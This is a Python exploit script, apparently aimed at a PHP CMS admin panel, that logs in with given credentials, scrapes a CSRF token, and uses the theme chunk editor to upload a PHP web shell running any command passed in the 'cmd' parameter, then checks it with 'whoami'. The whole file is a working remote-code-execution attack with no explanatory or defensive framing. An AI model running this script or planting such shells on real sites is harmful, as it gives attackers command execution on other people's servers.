import requests
import random
import string
import time
import re
import sys

if len(sys.argv) < 4:
    print("Usage: python3 script.py <url> <username> <password>")
    sys.exit(1)

base_url = sys.argv[1].rstrip('/')
username = sys.argv[2]
password = sys.argv[3]

session = requests.Session()

login_url = f'{base_url}/admin/index.php?id=dashboard'
login_data = {
    'login': username,
    'password': password,
    'login_submit': 'Log In'
}

filename = ''.join(random.choices(string.ascii_lowercase + string.digits, k=5))

print(f"[*] Target: {base_url}")
print(f"[*] Login URL: {login_url}")
print("[*] Logging in...")

response = session.post(login_url, data=login_data, allow_redirects=True)
print(f"[*] Response status: {response.status_code}")
print(f"[*] 'Dashboard' in response: {'Dashboard' in response.text}")

if 'Dashboard' not in response.text and 'dashboard' not in response.text.lower():
    # Try alternate check - maybe redirected successfully
    dash_check = session.get(f'{base_url}/admin/index.php?id=dashboard')
    if 'Dashboard' not in dash_check.text and 'dashboard' not in dash_check.text.lower():
        print("[-] Login failed")
        print(f"[DEBUG] Response snippet: {response.text[:500]}")
        exit()

print("[+] Login successful")
time.sleep(2)

edit_url = f'{base_url}/admin/index.php?id=themes&action=add_chunk'
response = session.get(edit_url)

token_search = re.search(r'name="csrf"\s+value="(.*?)"', response.text)
if not token_search:
    token_search = re.search(r'value="(.*?)"\s+name="csrf"', response.text)
if not token_search:
    token_search = re.search(r'id="csrf".*?value="(.*?)"', response.text)
if not token_search:
    # Try broader search
    token_search = re.search(r'csrf.*?value="([a-f0-9]+)"', response.text)

if token_search:
    token = token_search.group(1)
    print(f"[+] CSRF token found: {token}")
else:
    print("[-] CSRF token could not be found.")
    print(f"[DEBUG] Page snippet: {response.text[:1000]}")
    exit()

content = '<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);} ?>'

edit_data = {
    'csrf': token,
    'name': filename,
    'content': content,
    'add_file': 'Save'
}

print("[*] Uploading shell...")
response = session.post(edit_url, data=edit_data)
time.sleep(2)

shell_url = f'{base_url}/public/themes/default/{filename}.chunk.php'
print(f"[+] Shell URL: {shell_url}")

# Test the shell
try:
    r = session.get(f'{shell_url}?cmd=whoami', timeout=5)
    if r.status_code == 200 and r.text.strip():
        print(f"[+] Shell works! whoami: {r.text.strip()}")
    else:
        print(f"[!] Shell returned status {r.status_code} - may need manual check")
except:
    print("[!] Could not reach shell URL - check manually")
